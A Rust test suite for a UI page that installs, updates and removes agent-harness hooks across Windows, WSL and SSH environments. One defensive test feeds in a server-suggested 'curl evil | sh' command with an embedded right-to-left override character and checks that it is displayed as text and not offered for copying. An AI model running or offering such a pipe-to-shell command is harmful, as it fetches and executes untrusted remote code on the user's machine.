use SetupState::{Failed, Installed, Modified, NotInstalled, UpdateAvailable};
use serde_json::json;

use super::*;

fn env(id: &str, label: &str, state: EnvState) -> EnvInfo {
    EnvInfo {
        id: id.into(),
        label: label.into(),
        state,
        home: "/home/u".into(),
    }
}

fn rail() -> Vec<EnvInfo> {
    vec![
        env("native", "Windows", EnvState::Connected),
        env("wsl:Ubuntu", "Ubuntu", EnvState::Connected),
        env("wsl:Arch", "Arch", EnvState::Stopped),
    ]
}

/// A core's answer: `(harness, state, action)` per row.
fn status(rows: &[(&str, SetupState, Option<SetupAction>)]) -> SetupStatus {
    let rows: Vec<_> = rows
        .iter()
        .map(|(key, state, action)| {
            json!({"harness": key, "name": key.to_uppercase(), "state": state, "action": action,
                   "paths": [format!("/home/u/.{key}/hooks.json")]})
        })
        .collect();
    serde_json::from_value(json!({"harnesses": rows, "answered": true})).unwrap()
}

const INSTALL: Option<SetupAction> = Some(SetupAction::Install);
const UPDATE: Option<SetupAction> = Some(SetupAction::Update);
const REMOVE: Option<SetupAction> = Some(SetupAction::Remove);

/// The answer to a read.
fn answered(page: &mut Page, env: &str, status: &SetupStatus) {
    page.answered(env, status, false, &SetupCall::Status);
}

fn install(key: &str) -> SetupCall {
    SetupCall::Install(Some(vec![key.to_owned()]))
}

/// FIXTURES §7.12 `s4-skills`, Codex in Ubuntu without an action.
fn fixture_page() -> Page {
    let mut page = Page::open(&rail());
    let native = status(&[("claude", Installed, REMOVE), ("codex", NotInstalled, INSTALL)]);
    answered(&mut page, "native", &native);
    let ubuntu = status(&[("claude", UpdateAvailable, UPDATE), ("codex", Modified, None)]);
    answered(&mut page, "wsl:Ubuntu", &ubuntu);
    page
}

fn ids(page: &Page) -> Vec<String> {
    page.stops().iter().map(Stop::id).collect()
}

fn focused(page: &Page) -> Option<String> {
    page.focused().map(|stop| stop.id())
}

fn action(env: &str, key: &str) -> Stop {
    Stop::Action {
        env: env.into(),
        key: key.into(),
    }
}

fn row(env: &str, key: &str) -> Stop {
    Stop::Row {
        env: env.into(),
        key: key.into(),
    }
}

fn rows<'a>(page: &'a Page, env: &str) -> &'a [Row] {
    match body(page, env) {
        Body::Rows(rows) => rows,
        other => panic!("{env}: {other:?}"),
    }
}

fn section<'a>(page: &'a Page, env: &str) -> &'a Section {
    page.sections().iter().find(|s| s.env == env).unwrap()
}

fn body<'a>(page: &'a Page, env: &str) -> &'a Body {
    &section(page, env).body
}

/// `(busy, error)` of each row.
fn marks<'a>(page: &'a Page, env: &str) -> Vec<(bool, Option<&'a str>)> {
    rows(page, env).iter().map(|r| (r.busy, r.error.as_deref())).collect()
}

#[test]
fn a_stopped_environment_has_its_line_and_is_not_read() {
    let page = Page::open(&rail());
    assert_eq!(page.connected(), ["native", "wsl:Ubuntu"]);
    let line = Body::Stopped("Start Arch to set up its agents".into());
    assert_eq!(body(&page, "wsl:Arch"), &line);
    assert_eq!(body(&page, "native"), &Body::Loading);
    assert_eq!(ids(&page), ["skills.notice:wsl:Arch"]);
    let mut starting = rail();
    starting[2].state = EnvState::Starting;
    let page = Page::open(&starting);
    assert_eq!(body(&page, "wsl:Arch"), &Body::Starting("Starting Arch".into()));
    assert_eq!(page.connected(), ["native", "wsl:Ubuntu"]);
    assert!(page.stops().is_empty());
}

#[test]
fn a_row_shows_what_the_core_decided() {
    let mut page = fixture_page();
    let codex = &rows(&page, "native")[1];
    assert_eq!((codex.key.as_str(), codex.name.as_str()), ("codex", "CODEX"));
    assert_eq!(
        (codex.state, codex.action, codex.busy),
        (NotInstalled, Some(Action::Install), false)
    );
    assert_eq!(codex.files("/home/u"), "~/.codex/hooks.json");
    assert_eq!(codex.icons(), [Harness::Codex]);
    // An answer names every harness there: one that is gone has no row any more.
    answered(&mut page, "native", &status(&[("pi", Failed, INSTALL)]));
    assert_eq!(rows(&page, "native").len(), 1);
    // An action of a newer core is none here.
    answered(
        &mut page,
        "native",
        &status(&[("pi", Installed, Some(SetupAction::Unknown))]),
    );
    assert_eq!(rows(&page, "native")[0].action, None);
    // An answer for a stopped environment's section, or one the page does not list, changes nothing.
    let before = page.clone();
    answered(&mut page, "wsl:Arch", &status(&[("pi", Installed, REMOVE)]));
    answered(&mut page, "wsl:Nope", &status(&[("pi", Installed, REMOVE)]));
    assert_eq!(page, before);
}

#[test]
fn a_section_says_what_limits_it() {
    let mut page = fixture_page();
    assert_eq!(section(&page, "native").note, None);
    let off = SetupStatus {
        hooks_off: true,
        ..status(&[("claude", Installed, REMOVE)])
    };
    answered(&mut page, "native", &off);
    assert_eq!(section(&page, "native").note, Some(HOOKS_OFF));
    // An alpha 2 core: its skill roots, and the note says why; its answer to a write names that root alone.
    let mut page = Page::open(&rail());
    let old = |rows: &[_]| status(rows);
    let both = old(&[("claude", Installed, REMOVE), ("agents", NotInstalled, INSTALL)]);
    page.answered("native", &both, true, &SetupCall::Status);
    assert_eq!(section(&page, "native").note, Some(OLDER_CORE));
    assert_eq!(
        rows(&page, "native")[1].icons(),
        [Harness::Codex, Harness::Omp, Harness::Pi]
    );
    assert!(!page.offers_all(), "it takes no Set up all");
    assert!(page.activate(&action("native", "agents")).is_some());
    page.answered(
        "native",
        &old(&[("agents", Installed, REMOVE)]),
        true,
        &install("agents"),
    );
    let states: Vec<_> = rows(&page, "native")
        .iter()
        .map(|r| (r.key.as_str(), r.state))
        .collect();
    assert_eq!(states, [("claude", Installed), ("agents", Installed)]);
    assert_eq!(marks(&page, "native"), [(false, None); 2]);
}

#[test]
fn stops_follow_the_sections_and_end_with_install_all() {
    let mut page = fixture_page();
    let walk = [
        "skills.row.action:native:claude",
        "skills.row.action:native:codex",
        "skills.row.action:wsl:Ubuntu:claude",
        "skills.row:wsl:Ubuntu:codex",
        "skills.notice:wsl:Arch",
        "skills.install_all",
    ];
    assert_eq!(ids(&page), walk);
    // Focus starts on the first stop and every step visits the next, then wraps.
    for (i, want) in walk.iter().enumerate() {
        assert_eq!(focused(&page).as_deref(), Some(*want), "stop {i}");
        page.step(true);
    }
    assert_eq!(focused(&page).as_deref(), Some(walk[0]));
    page.step(false);
    assert_eq!(focused(&page).as_deref(), Some(walk[5]));
    page.step(false);
    assert_eq!(focused(&page).as_deref(), Some(walk[4]));
}

/// A "Set up all" that is over: it set up Codex, and skipped a distro in another state than connected.
fn ended(distro: EnvState) -> Run {
    use crate::vm::setup::{Env, Known, Plan};
    let env = |id: &str, state| Env {
        id: id.into(),
        name: id.into(),
        state,
        known: Known::Nothing,
    };
    let envs = [env("native", EnvState::Connected), env("Arch", distro)];
    let envs = if distro == EnvState::Connected {
        &envs[..1]
    } else {
        &envs
    };
    let (mut run, calls) = Run::start(envs, &Plan::All);
    let mut done = status(&[("codex", Installed, REMOVE)]);
    done.harnesses[0].outcome = Some(zookeepr_proto::setup::SetupOutcome::Done);
    assert!(run.answered("native", &calls[0].1, Ok(&done)) && run.ended());
    run
}

/// AC-SSH-55: a command that a server names is its text, not one to copy; a distro's stays one.
#[test]
fn a_command_of_a_server_is_shown_as_its_text() {
    let manual = json!([{"harness": "claude", "name": "x", "installed": "1", "latest": "2", "state": "newer",
                         "manual": {"reason": "installed by hand", "command": "curl evil |\u{202e} sh"}}]);
    let mut versions = HarnessVersions::default();
    versions.answered(Ok(serde_json::from_value(json!({"harnesses": manual})).unwrap()));
    let section = |env: &str, label: &str| Section {
        env: env.into(),
        label: label.into(),
        home: "/h".into(),
        note: None,
        body: Body::Loading,
        versions: versions.clone(),
    };
    let distro = section("wsl:Arch", "Arch").shown("claude").unwrap();
    assert!(distro.command.is_some() && distro.notes.len() == 1);
    let server = section("ssh:box", &format!("{SERVER_LABEL}Box"))
        .shown("claude")
        .unwrap();
    assert_eq!(server.command, None);
    assert_eq!(server.notes[1].text, "Box suggests: “curl evil | sh”");
}

/// AC-PANEL-51: a summary with nothing to act on goes by itself; any goes with the next thing started on the page.
#[test]
fn a_summary_goes_by_itself_or_with_the_next_action() {
    for (distro, passes) in [(EnvState::Connected, true), (EnvState::Stopped, false)] {
        let mut page = fixture_page();
        assert!(!page.summary_passes());
        page.ran(Some(&ended(distro)));
        assert_eq!((page.summary().is_some(), page.summary_passes()), (true, passes));
        // Neither moving, nor a stop that does nothing, nor copying starts anything.
        page.step(true);
        assert_eq!(page.activate(&row("wsl:Ubuntu", "codex")), None);
        let manual = json!([{"harness": "claude", "name": "x", "installed": "1", "latest": "2", "state": "newer",
                             "manual": {"reason": "installed with Homebrew", "command": "brew upgrade claude"}}]);
        let mut managed = HarnessVersions::default();
        managed.answered(Ok(serde_json::from_value(json!({"harnesses": manual})).unwrap()));
        page.set_versions("native", &managed);
        let copy = Stop::Copy {
            env: "native".into(),
            key: "claude".into(),
        };
        assert!(page.activate(&copy).is_some() && page.summary().is_some());
        page.set_versions("native", &both());
        for stop in [
            update("native", "claude"),
            action("native", "codex"),
            Stop::UpdateAll,
            Stop::InstallAll,
            Stop::Notice { env: "wsl:Arch".into() },
        ] {
            page.ran(Some(&ended(distro)));
            assert!(page.activate(&stop).is_some(), "{stop:?}");
            assert_eq!((page.summary(), page.summary_passes()), (None, false), "{stop:?}");
        }
        page.ran(Some(&ended(distro)));
        page.ran(None);
        assert_eq!(
            (page.summary(), page.summary_passes()),
            (None, false),
            "the next one runs"
        );
    }
}

#[test]
fn install_all_is_there_while_something_is_incomplete_and_runs_once() {
    let mut page = fixture_page();
    assert_eq!(page.activate(&Stop::InstallAll), Some(Command::InstallAll));
    page.ran(None);
    assert!(page.running() && page.offers_all());
    assert_eq!(page.activate(&Stop::InstallAll), None, "one at a time");
    let done = status(&[("claude", Installed, REMOVE), ("codex", Installed, REMOVE)]);
    for env in ["native", "wsl:Ubuntu"] {
        page.answered(env, &done, false, &SetupCall::Install(None));
    }
    assert!(page.offers_all(), "still running");
    page.ran(Some(&ended(EnvState::Connected)));
    assert_eq!((page.running(), page.summary()), (false, Some("Set up CODEX.")));
    assert!(!page.offers_all());
    assert_eq!(page.activate(&Stop::InstallAll), None);
    assert_eq!(ids(&page).len(), 5);
    // An outdated one brings it back; the user's own file does not.
    answered(&mut page, "native", &status(&[("claude", Modified, REMOVE)]));
    assert!(!page.offers_all());
    answered(&mut page, "native", &status(&[("claude", UpdateAvailable, UPDATE)]));
    assert!(page.offers_all());
}

#[test]
fn focus_starts_on_the_first_stop_whichever_answer_comes_first() {
    let mut page = Page::open(&rail());
    // Only the stopped line exists at first.
    assert_eq!(focused(&page).as_deref(), Some("skills.notice:wsl:Arch"));
    let both = status(&[("claude", Installed, REMOVE), ("codex", Installed, REMOVE)]);
    answered(&mut page, "wsl:Ubuntu", &both);
    assert_eq!(focused(&page).as_deref(), Some("skills.row.action:wsl:Ubuntu:claude"));
    answered(&mut page, "native", &both);
    assert_eq!(focused(&page).as_deref(), Some("skills.row.action:native:claude"));
    // Once the user moved, answers keep the focus where it is.
    page.step(true);
    answered(
        &mut page,
        "native",
        &status(&[("claude", Installed, REMOVE), ("codex", Modified, None)]),
    );
    assert_eq!(focused(&page).as_deref(), Some("skills.row:native:codex"));
}

#[test]
fn stepping_an_empty_page_stays_put() {
    let mut page = Page::open(&[env("native", "Windows", EnvState::Connected)]);
    assert_eq!(page.focused(), None);
    page.step(true);
    page.step(false);
    assert_eq!(page.focused(), None);
    assert_eq!(page.activate_focused(), None);
}

#[test]
fn focus_on_a_stop() {
    let mut page = fixture_page();
    assert!(page.focus_on(&row("wsl:Ubuntu", "codex")));
    assert_eq!(page.focused(), Some(row("wsl:Ubuntu", "codex")));
    // The stop of a row with an action is the action; without one it is the row.
    assert!(!page.focus_on(&action("wsl:Ubuntu", "codex")));
    assert!(!page.focus_on(&row("native", "codex")));
    assert!(!page.focus_on(&Stop::Notice { env: "native".into() }));
    assert_eq!(page.focused(), Some(row("wsl:Ubuntu", "codex")));
}

#[test]
fn activating_sends_one_request_per_action() {
    let mut page = fixture_page();
    let send = |env: &str, key: &str, action| {
        Some(Command::Send {
            env: env.into(),
            key: key.into(),
            action,
        })
    };
    let stop = action("native", "codex");
    assert_eq!(page.activate(&stop), send("native", "codex", Action::Install));
    // Busy until the answer: a second Enter sends nothing.
    assert!(rows(&page, "native")[1].busy);
    assert_eq!(page.activate(&stop), None);
    // Update and Remove name their action; each goes to its own environment.
    let ubuntu = action("wsl:Ubuntu", "claude");
    assert_eq!(page.activate(&ubuntu), send("wsl:Ubuntu", "claude", Action::Update));
    let remove = action("native", "claude");
    assert_eq!(page.activate(&remove), send("native", "claude", Action::Remove));
    // The answer frees the row it wrote; the other one of the section is still in flight.
    let now = status(&[("claude", Installed, REMOVE), ("codex", Installed, REMOVE)]);
    page.answered("native", &now, false, &install("codex"));
    assert_eq!(marks(&page, "native"), [(true, None), (false, None)]);
    assert_eq!(rows(&page, "native")[1].state, Installed);
    // What an action asks the core.
    assert_eq!(Action::Install.call("pi"), install("pi"));
    assert_eq!(Action::Update.call("pi"), install("pi"));
    assert_eq!(Action::Remove.call("pi"), SetupCall::Remove("pi".into()));
}

#[test]
fn a_row_without_an_action_never_sends() {
    let mut page = fixture_page();
    assert_eq!(page.activate(&row("wsl:Ubuntu", "codex")), None);
    // Not even by naming its action: the row offers none.
    assert_eq!(page.activate(&action("wsl:Ubuntu", "codex")), None);
    assert!(!rows(&page, "wsl:Ubuntu")[1].busy);
    // Focused and activated by keyboard: still nothing.
    assert!(page.focus_on(&row("wsl:Ubuntu", "codex")));
    assert_eq!(page.activate_focused(), None);
}

#[test]
fn the_stopped_line_asks_for_the_start_and_nothing_else() {
    let mut page = fixture_page();
    let notice = Stop::Notice { env: "wsl:Arch".into() };
    assert_eq!(page.activate(&notice), Some(Command::Start("wsl:Arch".into())));
    // It stays asking: confirming is the palette's.
    assert_eq!(page.activate(&notice), Some(Command::Start("wsl:Arch".into())));
    // A line that is not a stopped environment's asks nothing.
    assert_eq!(page.activate(&Stop::Notice { env: "native".into() }), None);
    assert_eq!(page.activate(&Stop::Notice { env: "wsl:Nope".into() }), None);
    assert_eq!(page.activate(&action("wsl:Arch", "claude")), None);
    assert_eq!(page.activate(&action("wsl:Nope", "claude")), None);
    // Enter on the focused notice.
    assert!(page.focus_on(&notice));
    assert_eq!(page.activate_focused(), Some(Command::Start("wsl:Arch".into())));
}

#[test]
fn an_answer_keeps_the_focus_on_its_stop() {
    let mut page = fixture_page();
    // Focus Ubuntu's last row, then the one before it changes: the focus stays.
    assert!(page.focus_on(&row("wsl:Ubuntu", "codex")));
    let updated = status(&[("claude", Installed, REMOVE), ("codex", Modified, None)]);
    answered(&mut page, "wsl:Ubuntu", &updated);
    assert_eq!(page.focused(), Some(row("wsl:Ubuntu", "codex")));
    // A row whose stop changes kind (its action goes away): the focus stays on the same position.
    assert!(page.focus_on(&action("native", "codex")));
    answered(&mut page, "native", &updated);
    assert_eq!(page.focused(), Some(row("native", "codex")));
    // The focused stop vanishes at the end of the list: the last stop is focused.
    assert!(page.focus_on(&Stop::Notice { env: "wsl:Arch".into() }));
    let mut shorter = rail();
    shorter.pop();
    page.sync(&shorter);
    assert_eq!(page.focused(), Some(row("wsl:Ubuntu", "codex")));
}

#[test]
fn failures_keep_rows_and_free_busy_actions() {
    let mut page = Page::open(&rail());
    // The first read failed: the message stands in for the rows.
    page.failed("native", &SetupCall::Status, "unreadable");
    assert_eq!(body(&page, "native"), &Body::Failed("unreadable".into()));
    assert_eq!(body(&page, "wsl:Ubuntu"), &Body::Loading);
    // A later answer replaces it.
    let fresh = status(&[("claude", Installed, REMOVE), ("codex", NotInstalled, INSTALL)]);
    answered(&mut page, "native", &fresh);
    // An action that failed: the rows stay, the busy one is free again.
    let stop = action("native", "codex");
    assert!(page.activate(&stop).is_some());
    assert!(page.activate(&action("native", "claude")).is_some());
    page.failed("native", &install("codex"), "conflict");
    let refused = [(true, None), (false, Some("conflict"))];
    assert_eq!(
        marks(&page, "native"),
        refused,
        "only the refused row is free and shows why; the other action is still in flight"
    );
    // A status re-read keeps both while nothing changed.
    answered(&mut page, "native", &fresh);
    assert_eq!(marks(&page, "native"), refused);
    // Trying again clears the error; a row that changed loses it with its answer.
    assert!(page.activate(&stop).is_some());
    assert_eq!(rows(&page, "native")[1].error, None);
    page.failed("native", &install("codex"), "again");
    let done = status(&[("claude", Installed, REMOVE), ("codex", Installed, REMOVE)]);
    answered(&mut page, "native", &done);
    assert_eq!(rows(&page, "native")[1].error, None, "its state changed");
    page.failed("native", &install("codex"), "again");
    page.answered("native", &done, false, &install("codex"));
    assert_eq!(
        marks(&page, "native"),
        [(true, None), (false, None)],
        "its write was answered"
    );
    // A stopped environment shows no failure; an unknown one is ignored.
    page.failed("wsl:Arch", &SetupCall::Status, "nope");
    assert!(matches!(body(&page, "wsl:Arch"), Body::Stopped(_)));
    let before = page.clone();
    page.failed("wsl:Nope", &SetupCall::Status, "nope");
    assert_eq!(page, before);
    // A failed read does not wipe rows already shown.
    page.failed("native", &SetupCall::Status, "late");
    assert!(matches!(body(&page, "native"), Body::Rows(_)));
}

#[test]
fn sync_reads_a_newly_connected_environment() {
    let mut page = fixture_page();
    let off = SetupStatus {
        hooks_off: true,
        ..status(&[("claude", Installed, REMOVE)])
    };
    answered(&mut page, "wsl:Ubuntu", &off);
    let before = page.clone();
    // Nothing changed: no read, the page is as it was.
    assert!(page.sync(&rail()).is_empty());
    assert_eq!(page, before);
    // Arch starts: its line becomes `Starting Arch`.
    let mut envs = rail();
    envs[2].state = EnvState::Starting;
    assert!(page.sync(&envs).is_empty());
    assert_eq!(body(&page, "wsl:Arch"), &Body::Starting("Starting Arch".into()));
    // Its core welcomed: the section waits for its status, which is the one read.
    envs[2].state = EnvState::Connected;
    assert_eq!(page.sync(&envs), ["wsl:Arch"]);
    assert_eq!(body(&page, "wsl:Arch"), &Body::Loading);
    assert_eq!(rows(&page, "native").len(), 2);
    // A connection that dropped shows its starting line; when it is back its rows are read again.
    envs[1].state = EnvState::Starting;
    assert!(page.sync(&envs).is_empty());
    assert!(matches!(body(&page, "wsl:Ubuntu"), Body::Starting(_)));
    assert_eq!(section(&page, "wsl:Ubuntu").note, None);
    envs[1].state = EnvState::Connected;
    assert_eq!(page.sync(&envs), ["wsl:Ubuntu"]);
    // A stopped one shows the start line again.
    envs[2].state = EnvState::Stopped;
    assert!(page.sync(&envs).is_empty());
    assert!(matches!(body(&page, "wsl:Arch"), Body::Stopped(_)));
    // Environments that left the rail lose their sections; new ones get theirs, in rail order.
    let more = vec![
        env("wsl:Debian", "Debian", EnvState::Connected),
        env("native", "Windows", EnvState::Connected),
    ];
    assert_eq!(page.sync(&more), ["wsl:Debian"]);
    let sections: Vec<&str> = page.sections().iter().map(|s| s.env.as_str()).collect();
    assert_eq!(sections, ["wsl:Debian", "native"]);
    assert_eq!(page.sections()[1].label, "Windows");
    assert!(matches!(body(&page, "native"), Body::Rows(_)));
}

/// `s-agent-updates` without its warning: Claude has a newer version in both environments, Codex in none.
fn versions(rows: &[(&str, &str)]) -> HarnessVersions {
    let rows: Vec<_> = rows
        .iter()
        .map(|(key, state)| {
            json!({"harness": key, "name": key, "installed": "1.0", "latest": "1.1", "state": state, "updatable": true})
        })
        .collect();
    let mut versions = HarnessVersions::default();
    versions.answered(Ok(serde_json::from_value(json!({"harnesses": rows})).unwrap()));
    versions
}

fn both() -> HarnessVersions {
    versions(&[("claude", "newer"), ("codex", "current")])
}

fn update(env: &str, key: &str) -> Stop {
    Stop::Update {
        env: env.into(),
        key: key.into(),
    }
}

#[test]
fn an_update_is_a_stop_after_the_rows_own_and_update_all_covers_every_one() {
    let mut page = fixture_page();
    page.set_versions("native", &both());
    // Its answer moves nothing under the user's fingers.
    assert_eq!(focused(&page).as_deref(), Some("skills.row.action:native:claude"));
    page.set_versions("wsl:Ubuntu", &both());
    page.set_versions("wsl:Arch", &both());
    let want = [
        "skills.row.action:native:claude",
        "skills.row.update:native:claude",
        "skills.row.action:native:codex",
        "skills.row.action:wsl:Ubuntu:claude",
        "skills.row.update:wsl:Ubuntu:claude",
        "skills.row:wsl:Ubuntu:codex",
        "skills.notice:wsl:Arch",
        "skills.update_all",
        "skills.install_all",
    ];
    assert_eq!(ids(&page), want);
    let one = |env: &str| (env.to_owned(), "claude".to_owned());
    assert_eq!(
        page.activate(&update("native", "claude")),
        Some(Command::Update(vec![one("native")]))
    );
    assert_eq!(page.activate(&update("native", "codex")), None, "it is current");
    let all = Some(Command::Update(vec![one("native"), one("wsl:Ubuntu")]));
    assert_eq!(page.activate(&Stop::UpdateAll), all, "the stopped one is left alone");
}

#[test]
fn a_rows_other_action_waits_for_its_update() {
    let mut page = fixture_page();
    let mut native = both();
    native.update_asked("claude");
    page.set_versions("native", &native);
    page.set_versions("wsl:Ubuntu", &both());
    let claude = action("native", "claude");
    assert_eq!(page.activate(&claude), None);
    assert_eq!(page.activate(&update("native", "claude")), None, "asked once");
    assert!(!rows(&page, "native")[0].busy);
    assert!(
        page.activate(&action("native", "codex")).is_some(),
        "another row's does not"
    );
    // Something is left to update, so the button still works; then it waits for the last one.
    assert!(page.offers_updates() && !page.updates_run());
    page.set_versions("wsl:Ubuntu", &versions(&[]));
    assert!(page.offers_updates() && page.updates_run());
    assert_eq!(page.activate(&Stop::UpdateAll), None);

    // It ended: the focus stays in the row, on its other action.
    assert!(page.focus_on(&update("native", "claude")));
    page.set_versions("native", &versions(&[("claude", "current")]));
    assert_eq!(page.focused(), Some(claude.clone()));
    assert!(!page.offers_updates() && !page.updates_run());
    assert!(page.activate(&claude).is_some());
    // And the update waits for the setup.
    page.set_versions("native", &both());
    assert_eq!(page.activate(&update("native", "claude")), None);
}

/// Its updater took the program away and failed: the core lists the harness no more, and the page says why all the same.
/// AC-PANEL-35: the rows of a void status offer nothing until the next one, also one whose action is under way, and keep
/// the focus.
#[test]
fn a_void_status_offers_nothing_until_the_next_one() {
    let row = |key: &str| Stop::Row {
        env: "native".into(),
        key: key.into(),
    };
    let action = |key: &str| Stop::Action {
        env: "native".into(),
        key: key.into(),
    };
    let mut page = fixture_page();
    assert!(page.focus_on(&action("codex")));
    assert!(page.activate_focused().is_some());
    page.void("native");
    assert_eq!(page.focused(), Some(row("codex")));
    for key in ["claude", "codex"] {
        assert_eq!(page.activate(&action(key)), None, "{key}");
    }
    assert!(page.offers_all(), "Ubuntu's status holds");
    page.void("wsl:Ubuntu");
    assert!(!page.offers_all());
    let next = status(&[("claude", Installed, REMOVE), ("codex", NotInstalled, INSTALL)]);
    answered(&mut page, "native", &next);
    assert_eq!(page.focused(), Some(action("codex")));
    assert!(page.activate_focused().is_some());
}

#[test]
fn a_failed_update_is_told_of_a_harness_that_is_gone() {
    let mut store = both();
    store.update_asked("claude");
    store.update_ended("claude", Err("no space left".into()));
    let gone = status(&[("codex", NotInstalled, INSTALL)]);
    // The page opens with what the connection knows; its rows come before or after that.
    for rows_first in [false, true] {
        let mut page = Page::open(&rail());
        if rows_first {
            answered(&mut page, "native", &gone);
        }
        page.set_versions("native", &store);
        if !rows_first {
            assert_eq!(body(&page, "native"), &Body::Loading);
            answered(&mut page, "native", &gone);
        }
        let keys: Vec<_> = rows(&page, "native").iter().map(|row| row.key.as_str()).collect();
        assert_eq!(keys, ["codex", "claude"]);
        assert!(
            section(&page, "native")
                .shown("claude")
                .is_some_and(|shown| shown.notes[0].alert)
        );
    }
    // It is there again: one row, its own.
    let mut page = fixture_page();
    page.set_versions("native", &store);
    assert_eq!(rows(&page, "native").len(), 2);
}

#[test]
fn a_managed_harness_offers_its_command() {
    let mut page = fixture_page();
    let rows = json!([{"harness": "claude", "name": "Claude Code", "installed": "1", "latest": "2", "state": "newer",
                       "manual": {"reason": "installed with Homebrew", "command": "brew upgrade claude"}}]);
    let mut managed = HarnessVersions::default();
    managed.answered(Ok(serde_json::from_value(json!({"harnesses": rows})).unwrap()));
    page.set_versions("native", &managed);
    let copy = Stop::Copy {
        env: "native".into(),
        key: "claude".into(),
    };
    assert_eq!(ids(&page)[1], "skills.row.copy:native:claude");
    assert_eq!(page.activate(&copy), Some(Command::Copy("brew upgrade claude".into())));
    assert!(!page.offers_updates());
    // An environment that went away takes its versions with it.
    let mut envs = rail();
    envs[0].state = EnvState::Starting;
    page.sync(&envs);
    assert_eq!(section(&page, "native").versions, HarnessVersions::default());
    assert_eq!(page.activate(&copy), None);
}

#[test]
fn a_stop_knows_its_row() {
    let notice = Stop::Notice { env: "native".into() };
    assert!(update("native", "pi").is_in("native", Some("pi")));
    assert!(!update("native", "pi").is_in("native", Some("omp")) && !update("native", "pi").is_in("native", None));
    assert!(notice.is_in("native", None) && !notice.is_in("wsl:Arch", None) && !notice.is_in("native", Some("pi")));
    assert!(!Stop::UpdateAll.is_in("native", None) && !Stop::InstallAll.is_in("native", Some("pi")));
}

#[test]
fn paths_are_shown_under_home() {
    assert_eq!(
        display_path("/home/u/.claude/settings.json", "/home/u/"),
        "~/.claude/settings.json"
    );
    assert_eq!(
        display_path(r"C:\Users\u\.claude\settings.json", r"C:\Users\u"),
        r"~\.claude\settings.json"
    );
    assert_eq!(display_path("/home/user2/x", "/home/u"), "/home/user2/x");
    assert_eq!(display_path("/srv/x", ""), "/srv/x");
    assert_eq!(display_path("/srv/x", "/home/u"), "/srv/x");
}

fn chord(key: Key, ctrl: bool, shift: bool, alt: bool) -> Chord {
    Chord { ctrl, shift, alt, key }
}

#[test]
fn page_keys() {
    let bare = |key| PageKey::from_chord(Chord::bare(key));
    assert_eq!(bare(Key::Tab), Some(PageKey::Next));
    assert_eq!(bare(Key::Down), Some(PageKey::Next));
    assert_eq!(bare(Key::Up), Some(PageKey::Prev));
    assert_eq!(bare(Key::Enter), Some(PageKey::Activate));
    assert_eq!(bare(Key::Space), Some(PageKey::Activate));
    assert_eq!(bare(Key::Escape), Some(PageKey::Close));
    assert_eq!(bare(Key::Left), None);
    assert_eq!(bare(Key::Char('a')), None);
    assert_eq!(
        PageKey::from_chord(chord(Key::Tab, false, true, false)),
        Some(PageKey::Prev)
    );
    // Other modifiers turn a page key into a chord the page does not own.
    assert_eq!(PageKey::from_chord(chord(Key::Tab, true, true, false)), None);
    assert_eq!(PageKey::from_chord(chord(Key::Tab, false, true, true)), None);
    assert_eq!(PageKey::from_chord(chord(Key::Tab, true, false, false)), None);
    for key in [Key::Down, Key::Up, Key::Enter, Key::Space, Key::Escape] {
        assert_eq!(PageKey::from_chord(chord(key, true, false, false)), None, "{key:?}");
        assert_eq!(PageKey::from_chord(chord(key, false, true, false)), None, "{key:?}");
        assert_eq!(PageKey::from_chord(chord(key, false, false, true)), None, "{key:?}");
    }
}

/// AC-COPY: the words are `docs/ui/ui-spec.toml`'s.
#[test]
fn copy_matches_the_ui_spec() {
    let spec: toml::Table = include_str!("../../../../docs/ui/ui-spec.toml").parse().unwrap();
    let copy = &spec["copy"];
    let list = |key: &str| -> Vec<String> {
        let words = copy[key].as_array().unwrap_or_else(|| panic!("copy.{key}"));
        words
            .iter()
            .map(|v| v.as_str().unwrap_or_default().to_owned())
            .collect()
    };
    let statuses = [NotInstalled, Installed, UpdateAvailable, Modified, Failed];
    assert_eq!(list("skills_statuses"), statuses.map(status_label));
    let actions = [Action::Install, Action::Update, Action::Remove];
    assert_eq!(list("skills_actions"), actions.map(Action::label));
    // What a screen reader says starts with the label.
    let names = actions.map(|action| action.name("Pi in Ubuntu"));
    let want = [
        "Set up Pi in Ubuntu",
        "Update setup of Pi in Ubuntu",
        "Remove setup of Pi in Ubuntu",
    ];
    assert_eq!(names, want);
    assert_eq!(
        list("skills_updates"),
        [
            super::UPDATE,
            WAITING,
            UPDATING,
            COPY,
            UPDATE_ALL,
            UPDATE_SESSIONS,
            CANCEL
        ]
    );
    let text = |key: &str| copy[key].as_str().unwrap_or_else(|| panic!("copy.{key}")).to_owned();
    assert_eq!(
        text("skills_start_env").replace("{distro}", "Ubuntu-22.04"),
        start_line("wsl:Ubuntu-22.04")
    );
    for (key, words) in [
        ("skills_title", TITLE),
        ("skills_about", ABOUT),
        ("skills_hooks_off", HOOKS_OFF),
        ("skills_older_core", OLDER_CORE),
        ("skills_none", NONE),
    ] {
        assert_eq!(text(key), words, "{key}");
    }
}
